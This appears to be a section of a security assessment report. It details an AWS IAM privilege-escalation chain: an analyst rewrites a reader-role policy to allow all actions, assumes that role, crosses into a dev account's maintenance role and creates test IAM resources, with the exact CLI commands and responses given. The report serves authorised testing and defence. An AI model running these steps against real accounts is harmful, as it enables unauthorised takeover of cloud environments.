# 2. The Unremarkable Administrator

## Chain result

The starting principal was `arn:aws:iam::418274630117:user/reporting-analyst`, a Finance Ops reporting analyst. In the November 29 test, this principal's default policy version `v4` on the reader role was already broad. The analyst assumed the reader role, then that session assumed the dev maintenance role. The final principal was `arn:aws:sts::418274630228:assumed-role/ashford-dev-maintenance/task2-dev-20261129202603`. Under that session, the lab created and deleted a test IAM user and role. The dev role's attached policy allows all actions on all resources, subject to the organization SCP. This demonstrates administrative control in the dev account, with the SCP limits stated below.

## Edge 1 — broaden the policy attached to the reader role

**Current principal:** `arn:aws:iam::418274630117:user/reporting-analyst`.

**Action and exact target:** `iam:CreatePolicyVersion` on `arn:aws:iam::418274630117:policy/AshfordCrossAcctReaderAccess`, with `SetAsDefault` set to true. The attached identity policy `ReportingAnalystAccess`, statement `ChainB_AmendReaderPolicy`, allows `iam:CreatePolicyVersion`, `iam:SetDefaultPolicyVersion`, and `iam:DeletePolicyVersion` on this exact policy ARN, with no condition. The permissions boundary `ReportingAnalystBoundary`, statement `CapRead`, permits the IAM action family on all resources and has no condition; it does not remove these identity permissions. `AshfordGuardrails` has no deny for these policy-version actions.

**Call:**

```bash
aws iam create-policy-version \
  --policy-arn arn:aws:iam::418274630117:policy/AshfordCrossAcctReaderAccess \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"\u002a","Resource":"\u002a"}]}' \
  --set-as-default
```

**API response:**

```json
{
  "PolicyVersion": {
    "VersionId": "v4",
    "IsDefaultVersion": true,
    "CreateDate": "2026-11-29T20:01:20.751346+00:00"
  }
}
```

The follow-up calls in the validation returned:

```text
GetCallerIdentity: arn:aws:iam::418274630117:user/reporting-analyst
DefaultVersionId: v4
Attached policy: arn:aws:iam::418274630117:policy/AshfordCrossAcctReaderAccess
```

`get-policy-version` returned this document for the default version:

```json
{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"\u002a","Resource":"\u002a"}]}
```

Each escaped value is the JSON wildcard, meaning all actions or all resources. The attachment read-back proves this is the policy used by `ashford-crossacct-reader`.

**Capability created by this edge:** the attached reader-role policy permits all actions on all resources, apart from actions denied by higher-level controls. This change does not change the analyst's identity.

## Edge 2 — assume the reader role

**Current principal:** `arn:aws:iam::418274630117:user/reporting-analyst`.

**Caller-side permission:** `ReportingAnalystAccess`, statement `ChainB_AssumeReader`, allows `sts:AssumeRole` on exactly `arn:aws:iam::418274630117:role/ashford-crossacct-reader`, with no condition. The user boundary `CapRead` also includes `sts:AssumeRole` on all resources and has no condition; it caps but does not grant the action. `AshfordGuardrails` has no deny for `sts:AssumeRole`.

**Role trust:** `evidence/reader-role-trust-readback.json` shows an Allow for `sts:AssumeRole` where the AWS principal is exactly `arn:aws:iam::418274630117:user/reporting-analyst`; the trust has no condition. The reader role has no permissions boundary. Both the caller allow and target trust therefore match.

**Call and response:** the validation subshell called:

```bash
aws sts assume-role \
  --role-arn arn:aws:iam::418274630117:role/ashford-crossacct-reader \
  --role-session-name task2-reader-20261129202603
```

It captured the returned credentials into environment variables without printing them. The next API call, `aws sts get-caller-identity`, returned:

```json
{"Account":"418274630117","Arn":"arn:aws:sts::418274630117:assumed-role/ashford-crossacct-reader/task2-reader-20261129202603"}
```

**Capability created by this edge:** the caller became a session of the role whose attached policy was broadened in Edge 1.

## Edge 3 — assume the dev maintenance role

**Current principal:** `arn:aws:sts::418274630117:assumed-role/ashford-crossacct-reader/task2-reader-20261129202603`.

**Source permission and target:** the attached reader policy version `v4` allows `sts:AssumeRole` on all resources, with no condition. The reader role has no permissions boundary. The organization SCP has no deny for `sts:AssumeRole`.

**Target trust and limits:** `get-role` under the dev session returned this trust statement and no role boundary:

```json
{"Arn":"arn:aws:iam::418274630228:role/ashford-dev-maintenance","PermissionsBoundary":null,"Trust":{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":{"AWS":"arn:aws:iam::418274630117:root"},"Action":"sts:AssumeRole"}]}}
```

There is no trust condition. This accepts an authorized principal from prod; the reader policy supplies the source permission. `AshfordGuardrails` has no deny for role assumption. The source permission and target trust both matched this request.

**Call and response:** the validation subshell called:

```bash
aws sts assume-role \
  --role-arn arn:aws:iam::418274630228:role/ashford-dev-maintenance \
  --role-session-name task2-dev-20261129202603
```

It captured the returned credentials into environment variables without printing them. The next `GetCallerIdentity` call returned:

```json
{"Account":"418274630228","Arn":"arn:aws:sts::418274630228:assumed-role/ashford-dev-maintenance/task2-dev-20261129202603"}
```

**Capability created by this edge:** the reporting analyst's composed permissions crossed into the dev account as the maintenance role.

## Edge 4 — demonstrate administrative actions

**Current principal:** `arn:aws:sts::418274630228:assumed-role/ashford-dev-maintenance/task2-dev-20261129202603`.

**Policy and scope:** `list-attached-role-policies` returned:

```json
{"AttachedPolicies":[{"PolicyName":"AshfordDevMaintenanceAdmin","PolicyArn":"arn:aws:iam::418274630228:policy/AshfordDevMaintenanceAdmin"}]}
```

`get-policy` returned default version `v1`. `get-policy-version` returned:

```json
{"Version":"2012-10-17","Statement":[{"Sid":"DevAdmin","Effect":"Allow","Action":"\u002a","Resource":"\u002a"}]}
```

The escaped action and resource values mean all AWS actions on all resources; there is no condition. The role has no permissions boundary. `AshfordGuardrails` still denies `iam:CreateAccessKey`, `iam:CreateLoginProfile`, `organizations:LeaveOrganization`, and `account:CloseAccount`; those actions remain denied.

**Executed IAM calls and responses:**

```bash
aws iam create-user --user-name task2admin2026031192
aws iam create-role --role-name task2proofrole2026031192 \
  --assume-role-policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":{"Service":"lambda.amazonaws.com"},"Action":"sts:AssumeRole"}]}'
aws iam delete-role --role-name task2proofrole2026031192
aws iam delete-user --user-name task2admin2026031192
```

`CreateUser` returned:

```json
{"UserName":"task2admin2026031192","Arn":"arn:aws:iam::418274630228:user/task2admin2026031192"}
```

`CreateRole` returned:

```json
{"RoleName":"task2proofrole2026031192","Arn":"arn:aws:iam::418274630228:role/task2proofrole2026031192"}
```

`DeleteRole` and `DeleteUser` then returned success with no error. The test role had no permissions attached. These operations were run after the `GetCallerIdentity` response above in the same subshell, while the dev-session credentials were active. This directly demonstrates IAM administration in the dev account.

## Evidence and cleanup status

The responses above are from the November 29 lab terminal run. Selected fields are preserved in `evidence/dev-admin-validation-selected-fields.json`, clearly marked as a transcription rather than a signed export. After the test, the script restored `AshfordCrossAcctReaderAccess` to default version `v1`; the terminal reported that restoration succeeded.

A search of `~/trail` using the November 29 session names and test resource names returned only an older policy event: `CreatePolicyVersion` at `2026-11-19T03:45:26Z`, event `7e9cf63c-2eff-4c1a-9f04-28fd2b7f7c4c`, request `5PHdUy4cwqWvHBGsUWrMGaPvnepeIMEiR2HPwJTuVJGh1IIynVl2`, in `418274630117_CloudTrail_eu-west-1_20261119T0346Z_70fB56CA51C7fe8C.json.gz`. It is not evidence for the November 29 version `v4` test. The archived export places it in an earlier sequence: an `AssumeRole` request with session name `esc` at `03:45:28Z` (event `7d882ae8-df1c-45fd-901f-0dadd68f8312`) followed by a `CreateUser` denial at `03:45:29Z` (event `ea204ec9-128a-4361-8399-fafd9be61682`). No CloudTrail IDs for the November 29 reader session, dev session, or test resource operations have been located. The earlier signed evidence in `7-audit_trail.md` records the November 19 task0 chain; do not use those IDs as locators for the November 29 test.

The composition is the important point: policy-version control let the ordinary analyst broaden a role; role assumption activated those permissions; the broadened role could then enter a trusted maintenance role in another account. The final role's own all-action policy and the successful user and role lifecycle calls demonstrate the administrative result, while the listed SCP denies remain in force.
